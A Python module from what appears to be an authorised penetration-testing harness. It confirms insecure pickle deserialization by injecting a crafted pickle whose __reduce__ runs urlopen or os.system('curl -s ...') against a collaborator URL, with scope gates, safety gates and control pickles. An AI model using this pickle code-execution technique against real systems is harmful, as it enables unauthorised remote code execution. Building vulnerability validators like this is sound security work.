"""
Active insecure-deserialization confirmation leg (Python pickle, OOB).

The existing DeserializationValidator is deliberately PASSIVE: it fingerprints a
serialized-object FORMAT (Java/PHP/pickle/.NET) but declines to build a gadget
chain, because a working ysoserial/PHPGGC chain is weaponised code. This leg adds
the one active confirmation that stays on the safe side of that line -- the exact
posture the command-injection leg already uses:

  it proves EXECUTION out-of-band with a BENIGN beacon, not a destructive gadget.

For Python pickle specifically, a pickle whose `__reduce__` calls a stdlib fetch of
a unique collaborator URL proves the target deserialised attacker-controlled pickle
and executed the embedded callable -- confirmed deserialization RCE -- with a
payload whose ONLY effect is a loopback HTTP GET (it reads nothing, writes nothing,
destroys nothing; the callback is the whole payload). This is the deserialization
analogue of the command-injection leg's `curl <collaborator>` shell payload.

It fires only where a pickle SINK actually exists: a cookie/param whose current
value base64-decodes to pickle bytes. It replaces that value with the beacon
payload and watches for the callback. Scope-gated and, because it executes code on
the target, self-gated on validators.allow_mutating_replay regardless of HTTP
method (a GET that triggers RCE is still a state-changing action).

With validators.deserialization.execution_proof (off) a serialized Java object is tested too, by one
that only looks a name up when it is read (java_object_proof.py). PHP and .NET have no such object
without a gadget chain, so they stay with the passive format-confirmation validator.
"""
from __future__ import annotations
from harness import scope_lock

import base64
import os
import pickle
import urllib.request
from urllib.parse import urlsplit, parse_qsl

import httpx

import harness.collaborator as _collab
from harness import global_throttle, guardrails
from harness.control_outcome import CONTROL_FAILED, INCONCLUSIVE, PARTIAL_COVERAGE
from harness.models import Finding, HttpExchange
from harness.safety_gate import GatedAsyncClient, SafetyGateBlocked
from .routing import LabelRule
from .base import Validator, ValidationResult
from .send_failures import within_ceiling, write_shortfall
from .call_proof import ANY_ADDRESS, PROVEN, UNSENT, WRITE_CALL_REPEATS, CallProof, closing_calls, repeats_for
from . import effects as fx
from .injection_targets import replay_headers
from .java_object_proof import examine as examine_java, java_places

# Pickle protocol 2-5 frames start \x80 <proto>; protocol 0/1 are printable
# opcodes and always end with the STOP opcode '.'.
_PICKLE_PROTO_HEADERS = (b"\x80\x02", b"\x80\x03", b"\x80\x04", b"\x80\x05")


def _looks_like_pickle(raw: bytes) -> bool:
    if not raw:
        return False
    if raw[:2] in _PICKLE_PROTO_HEADERS or raw[:1] == b"\x80":
        return True
    # protocol 0/1: starts with a GLOBAL/MARK/DICT/LIST opcode and ends with STOP.
    return raw[:1] in (b"(", b"c", b"}", b"]", b"S") and raw.rstrip()[-1:] == b"."


def _b64_decodes_to_pickle(value: str) -> bool:
    v = (value or "").strip()
    if len(v) < 8:
        return False
    try:
        raw = base64.b64decode(v + "===", validate=False)
    except (ValueError, TypeError):
        return False
    return _looks_like_pickle(raw)


class _Beacon:
    """Its pickle reduces to a stdlib call that fetches `url` -- so unpickling it
    on the target performs a single loopback HTTP GET (the OOB proof) and nothing
    else. The class itself is never referenced in the serialized bytes (reduce
    replaces it with the global callable), so the target needs no custom import."""

    def __init__(self, url: str):
        self.url = url

    def __reduce__(self):
        return (urllib.request.urlopen, (self.url,))


class _ShellBeacon:
    """Fallback for targets where the urlopen reference can't reconstruct but a
    shell is reachable: reduces to `os.system('curl -s <url>')`. Same benign
    loopback fetch; still no destructive action."""

    def __init__(self, url: str):
        self.url = url

    def __reduce__(self):
        return (os.system, (f"curl -s {self.url}",))


def _pickle_payload(url: str, shell: bool = False) -> str:
    obj = _ShellBeacon(url) if shell else _Beacon(url)
    return base64.b64encode(pickle.dumps(obj)).decode()


def _harmless_pickle(url: str, shell: bool = False) -> str:
    """The control: the beacon's own text in a pickle that only holds it. Reading it calls
    nothing; a target that fetches addresses out of decoded values calls this one too."""
    return base64.b64encode(pickle.dumps((f"curl -s {url}" if shell else url,))).decode()


# A beacon whose connection never opened cannot have reached the target, so its
# callback is not waited on. Any other transport failure (a read timeout after
# the request was written) may have delivered it, so the callback window is
# still waited (the rule the SSRF leg applies). The run's gated client
# re-raises the transport's own error class (safety_gate._transport_error); a
# failed beacon is inconclusive, never a negative.
_NEVER_SENT = (httpx.ConnectError, httpx.ConnectTimeout, httpx.PoolTimeout,
               httpx.UnsupportedProtocol, httpx.LocalProtocolError)


def sink_candidates(exchange: HttpExchange) -> list[tuple[str, str]]:
    """(location, name) points where a base64-pickle value currently lives --
    the deserialization sink to overwrite. Cookies first (the classic pickle
    sink), then query/body params."""
    out: list[tuple[str, str]] = []
    headers = exchange.request_headers or {}
    cookie = headers.get("Cookie") or headers.get("cookie")
    if cookie:
        for part in cookie.split(";"):
            if "=" in part:
                n, _, v = part.strip().partition("=")
                if _b64_decodes_to_pickle(v):
                    out.append(("cookie", n))
    for n, v in parse_qsl(urlsplit(exchange.url).query, keep_blank_values=True):
        if _b64_decodes_to_pickle(v):
            out.append(("query", n))
    body = exchange.request_body or ""
    if body and "=" in body and _b64_decodes_to_pickle(body.split("=", 1)[-1]):
        for n, v in parse_qsl(body, keep_blank_values=True):
            if _b64_decodes_to_pickle(v):
                out.append(("body", n))
    return out


def writes_needed(sinks: int) -> int:
    """For `sinks` values on a write: both beacon forms each, and one closing proof."""
    return 2 * sinks + 2 * WRITE_CALL_REPEATS


class DeserializationOobValidator(Validator):
    name = "deserialization_oob"
    # Engagement-path labels this leg confirms (validators/routing.py).
    engagement_labels = LabelRule(phrases=("deserial", "pickle", "object injection"))
    finding_classes = {"deserialization", "insecure deserialization", "insecure_deserialization",
                       "pickle", "python pickle", "object injection"}
    active = True
    effects = frozenset({fx.READS, fx.WRITES, fx.USES_CREDENTIALS, fx.OUT_OF_BAND})

    def __init__(self, *, allowed_hosts: list[str] | None = None, timeout: float = 10.0,
                 collaborator=None, execution_proof=None):
        self.execution_proof = execution_proof      # execution_proof.ExecutionProof, or None (off)
        self.allowed_hosts = allowed_hosts or []
        self.timeout = timeout
        self._collab = collaborator

    def collab(self):
        return _collab.resolve(self._collab)

    def _sink_candidates(self, exchange: HttpExchange):
        return sink_candidates(exchange)

    def applies(self, finding: Finding, exchange: HttpExchange) -> bool:
        return super().applies(finding, exchange) and (
            bool(self._sink_candidates(exchange)) or self.has_java_object(exchange))

    def has_java_object(self, exchange: HttpExchange) -> bool:
        """Whether the Java check is on and has a value to replace."""
        return self.execution_proof is not None and bool(java_places(exchange))

    def _skip(self, why: str, guardrail=None) -> ValidationResult:
        return ValidationResult(self.name, "skipped", "deserialization", summary=why,
                                guardrail=guardrail.to_dict() if guardrail else None)

    def _mutate(self, exchange: HttpExchange, loc: str, name: str, payload: str):
        """Return (url, headers, body) with the pickle sink `name` set to `payload`."""
        headers = replay_headers(exchange)
        url, body = exchange.url, exchange.request_body
        if loc == "cookie":
            cur = headers.get("Cookie") or headers.get("cookie") or ""
            parts = []
            for part in cur.split(";"):
                k = part.strip().partition("=")[0]
                parts.append(f"{name}={payload}" if k == name else part.strip())
            headers["Cookie"] = "; ".join(p for p in parts if p)
        elif loc == "query":
            sp = urlsplit(url)
            q = [(k, payload if k == name else v)
                 for k, v in parse_qsl(sp.query, keep_blank_values=True)]
            from urllib.parse import urlencode, urlunsplit
            url = urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))
        elif loc == "body":
            from urllib.parse import urlencode
            pairs = [(k, payload if k == name else v)
                     for k, v in parse_qsl(body or "", keep_blank_values=True)]
            body = urlencode(pairs)
        return url, headers, body

    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        if not self.has_java_object(exchange):
            return await self._validate_pickle(finding, exchange)
        pickled = await self._validate_pickle(finding, exchange) if self._sink_candidates(exchange) else None
        if pickled is not None and pickled.confirmed:
            return pickled
        if self.allowed_hosts and not scope_lock.host_in_scope(exchange.url, self.allowed_hosts):
            return self._skip("target origin is out of scope",
                              guardrails.make("scope", reason="target origin is out of scope"))
        result = await examine_java(self, self.execution_proof, finding, exchange)
        if pickled is not None and not result.confirmed:
            result.summary = f"{pickled.summary} {result.summary}"
            result.evidence = f"{pickled.evidence} {result.evidence}".strip()
        return result

    async def _close(self, finding: Finding, exchange: HttpExchange, method: str, collab, loc: str, name: str,
                     shell: bool) -> tuple[CallProof, guardrails.Guardrail | None]:
        """The beacon that called against pickles that only hold an address (call_proof.py)."""
        held: list = []

        async def send(value: str):
            url, headers, body = self._mutate(exchange, loc, name, value)
            try:
                await global_throttle.acquire(self.run_context)
                async with GatedAsyncClient(self.run_context.gate, self.name, run_context=self.run_context, case_ref=finding.finding_id or "",
                                            timeout=self.timeout, follow_redirects=False, verify=False) as client:
                    return await client.request(method, url, headers=headers or None, content=body or None)
            except SafetyGateBlocked as e:
                held.append(guardrails.from_authorization(e.decision))
            except httpx.HTTPError as e:
                return None if isinstance(e, _NEVER_SENT) else ""      # else its call decides
            return None
        closing = await closing_calls(collab, send, lambda u: _pickle_payload(u, shell), lambda u: _harmless_pickle(u, shell),
                                      timeout=self.timeout, repeats=repeats_for(method))
        return closing, held[0] if held else None

    def _doubtful(self, loc: str, name: str, closing: CallProof, held) -> ValidationResult:
        fetches = closing.verdict == ANY_ADDRESS
        return ValidationResult(
            self.name, "inconclusive" if closing.verdict == UNSENT else "not_confirmed", "deserialization", confidence=0.0,
            control_outcome=CONTROL_FAILED if fetches else INCONCLUSIVE,
            summary=f"LEAD, not deserialization: the address in a pickle placed in the {loc} value {name!r} was called, but "
                    f"{closing.why}." + (" Check the value for server-side request forgery (ssrf)." if fetches else ""),
            evidence="Each repeat had an address of its own, so a late call counts for its own request.",
            limitation=closing.why, guardrail=held.to_dict() if held else None)

    def _may_try(self, finding: Finding, exchange: HttpExchange) -> tuple[list, str, ValidationResult | None]:
        """(the values the write ceiling pays for, a sentence that names the others, the refusal)."""
        host = urlsplit(exchange.url).hostname or ""
        if self.allowed_hosts and not scope_lock.host_in_scope(exchange.url, self.allowed_hosts):
            return [], "", self._skip(f"host {host!r} out of scope",
                              guardrails.make("scope", reason=f"host {host!r} out of scope"))
        # Executing code on the target is strictly stronger than a read, so require
        # the mutating opt-in regardless of the HTTP method carrying the cookie.
        if not self.run_context.gate.config.allow_mutating_replay:
            return [], "", self._skip("deserialization RCE beacon requires validators.allow_mutating_replay",
                              guardrails.make("mutating_replay_off",
                                              reason="a code-execution beacon is treated as a write"))
        sinks = self._sink_candidates(exchange)
        if not sinks:
            return [], "", self._skip("no base64-pickle value present to overwrite (no deserialization sink)")

        method, case_ref = (exchange.method or "GET").upper(), finding.finding_id or ""
        short = write_shortfall(self.run_context, self.name, case_ref, method, writes_needed(1),
                                "a pickle beacon in a write and its proof")
        if short is not None:
            return [], "", self._skip(*short)
        return (*within_ceiling(self.run_context, self.name, case_ref, method, sinks, writes_needed), None)

    async def _validate_pickle(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        sinks, left_out, refusal = self._may_try(finding, exchange)
        if refusal is not None:
            return refusal
        method = (exchange.method or "GET").upper()
        collab = self.collab()
        # Beacons that got no response: a check whose beacon never reached the
        # target is not a negative. The gate's refusal stops the remaining sends.
        refused, unsent, timed_out, sends = "", [], [], 0
        held = None   # G2b: the guardrail the gate's refusal named
        for loc, name in sinks:
            for shell in (False, True):  # urlopen beacon first, then os.system(curl) fallback
                if refused:
                    break
                token = collab.token()
                payload = _pickle_payload(collab.url(token), shell=shell)
                url, headers, body = self._mutate(exchange, loc, name, payload)
                label = f"{loc} {name!r} ({'os.system' if shell else 'urllib'} beacon)"
                sends += 1
                try:
                    await global_throttle.acquire(self.run_context)
                    async with GatedAsyncClient(self.run_context.gate, self.name, run_context=self.run_context, case_ref=finding.finding_id or "", timeout=self.timeout,
                                                follow_redirects=False, verify=False) as client:
                        await client.request(method, url, headers=headers or None,
                                             content=body or None)
                except SafetyGateBlocked as e:
                    refused = e.decision.reason
                    held = guardrails.from_authorization(e.decision)
                    continue
                except httpx.HTTPError as e:
                    if isinstance(e, _NEVER_SENT):
                        unsent.append(f"{label}: {e.__class__.__name__}")
                        continue
                    timed_out.append(f"{label}: {e.__class__.__name__}")
                if await collab.wait_for_hit(token, timeout=self.timeout):
                    closing, held = await self._close(finding, exchange, method, collab, loc, name, shell)
                    if closing.verdict != PROVEN:
                        return self._doubtful(loc, name, closing, held)
                    kind = "os.system(curl)" if shell else "urllib fetch"
                    return ValidationResult(
                        self.name, "confirmed", "deserialization", confidence=0.95,
                        summary=f"Insecure deserialization RCE confirmed: a pickle placed in the {loc} "
                                f"value {name!r} was deserialised and executed on the server.",
                        evidence=f"Replaced the base64-pickle {loc} {name!r} with a benign beacon "
                                 f"(pickle __reduce__ -> {kind} of a unique collaborator URL); the "
                                 f"target unpickled it and called back out-of-band, and again for each of "
                                 f"{len(closing.attacks)} repeats with an address of its own; pickles that only hold such an "
                                 f"address, sent as often in a random order, were not called. Proof of code "
                                 f"execution via deserialization -- no gadget chain, no destructive payload.",
                        impact_facts={"code_execution": True})
        unanswered = len(unsent) + len(timed_out) + (1 if refused else 0)
        if unanswered:
            answered = sends - unanswered
            why = "; ".join(([f"refused by the safety gate ({refused})"] if refused else [])
                            + (unsent + timed_out)[:3])
            waited = (f" {len(timed_out)} beacon(s) whose response failed after sending were still "
                      f"waited on without a hit." if timed_out else "")
            return ValidationResult(
                self.name, "blocked" if refused and not answered else "inconclusive", "deserialization",
                confidence=0.0,
                summary=f"Deserialization check incomplete: {unanswered} of {sends} beacon send(s) got "
                        f"no response ({why}); not a negative result",
                evidence=f"Overwrote {len(sinks)} pickle-shaped sink(s) with a benign beacon payload; "
                         f"{answered} answered beacon(s) drew no collaborator hit, but a beacon that "
                         f"never reached the target cannot call back.{waited}",
                guardrail=held.to_dict() if held else None)
        unavailable = _collab.unavailable_result(collab, exchange.url, self.name, "deserialization")
        if unavailable is not None:
            return unavailable
        return ValidationResult(
            self.name, "not_confirmed", "deserialization", confidence=0.0,
            summary="No out-of-band callback -- the pickle value does not appear to be deserialised unsafely",
            evidence=f"Overwrote {len(sinks)} pickle-shaped sink(s) with a benign beacon payload; "
                     f"no collaborator hit within the window." + left_out,
            control_outcome=PARTIAL_COVERAGE if left_out else "")
